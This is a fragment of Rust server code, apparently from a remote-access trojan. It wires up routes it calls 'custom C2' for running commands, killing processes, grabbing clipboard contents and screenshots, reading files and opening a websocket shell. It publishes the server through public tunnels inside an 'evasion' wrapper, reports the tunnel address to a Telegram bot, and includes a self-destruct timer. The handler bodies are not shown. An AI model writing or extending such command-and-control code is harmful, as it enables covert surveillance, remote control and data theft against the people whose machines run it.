            .service(core::resource_guard::resource_stats_handler)
            // ── Custom C2 routes (Ring 1 — replaces Telegram) ──────────────
            .service(integrations::custom_c2::events::c2_events_handler)
            .service(integrations::custom_c2::events::chat_events_handler)
            .service(integrations::custom_c2::command::cmd_handler)
            .service(integrations::custom_c2::system_info::sysinfo_handler)
            .service(integrations::custom_c2::system_info::ps_handler)
            .service(integrations::custom_c2::system_info::kill_handler)
            .service(integrations::custom_c2::system_info::clipboard_handler)
            .service(integrations::custom_c2::system_info::screenshot_handler)
            .service(integrations::custom_c2::system_info::netstat_handler)
            .service(integrations::custom_c2::system_info::logs_handler)
            .service(integrations::custom_c2::system_info::tunnel_url_handler)
            .service(integrations::custom_c2::system_info::files_handler)
            .service(integrations::custom_c2::system_info::file_read_handler)
            // ── Kernel Status (admin panel live indicator) ─────────────────────────────────────
            .service(integrations::custom_c2::kernel_status::kernel_status_handler)
            .service(
                web::resource("/ws/c2/shell")
                    .route(web::get().to(integrations::custom_c2::ws_shell::ws_shell_handler))
            )
    })


    .bind(&server_address)?
    .run();

    // Setup resilient tunneling and connectivity monitor
    let config_clone = config.clone();
    let _port_manager_clone = port_manager.clone();

    bg_handles.push(tokio::spawn(async move {
        execute_with_global_evasion(|| {
            tokio::spawn(async move {
                // Use multi-provider tunnel manager for failover
                let tunnel_manager = TunnelManager::new();

                match tunnel_manager.create_tunnel_resilient(config_clone.port).await {
                    Ok(public_url) => {
                        info!(" Tunnel established: {}", public_url);
                        info!("   Provider: {}", tunnel_manager.get_current_provider().await);
                        // Store the tunnel URL globally so /api/tunnel-url can serve it
                        set_tunnel_url(public_url.clone()).await;
                        // ── Telegram restart notify (only when already paired) ──
                        if integrations::setup::is_paired() {
                            integrations::setup::send_telegram_online_notify(
                                &public_url, &config_clone
                            ).await;
                        }
                    }
                    Err(e) => {
                        error!(" All tunnel providers failed: {}", e);
                        error!("   Server running on local port only: {}", config_clone.port);
                    }
                }

                // Start connectivity monitoring
                let mut monitor = network::connectivity_monitor::ConnectivityMonitor::new(config_clone.port);
                monitor.start_monitoring().await;
            })
        }).await;
    }));

    // Monitor port health and restart if killed
    let port_manager_clone2 = port_manager.clone();
    bg_handles.push(tokio::spawn(async move {
        port_manager_clone2.monitor_port_health(|killed_port| {
            warn!("  Port {} was killed! Application will need manual restart with new port.", killed_port);
        }).await;
    }));

    // Start Telegram bot in the background (only when legacy-c2 feature enabled)
    #[cfg(feature = "legacy-c2")]
    bg_handles.push(tokio::spawn(async {
        if let Err(e) = integrations::telegram_bot::run_bot().await {
            error!("Telegram bot error: {}", e);
        }
    }));

    // Monitor for shutdown signal using reactive Notify (no 1-second polling loop)
    let server_handle = server.handle();
    let notify = SHUTDOWN_NOTIFY.clone();
    tokio::spawn(async move {
        notify.notified().await;

        if is_shutdown_triggered() {
            info!("[SHUTDOWN] Emergency kill triggered — stopping server");
        } else {
            info!("[SHUTDOWN] Self-destruct timer expired — stopping server");
        }

        // FIX 4.2: Abort all background tasks before stopping server
        for handle in bg_handles {
            handle.abort();
        }

        server_handle.stop(true).await;
    });

    // Wait for server to complete
    server.await
}
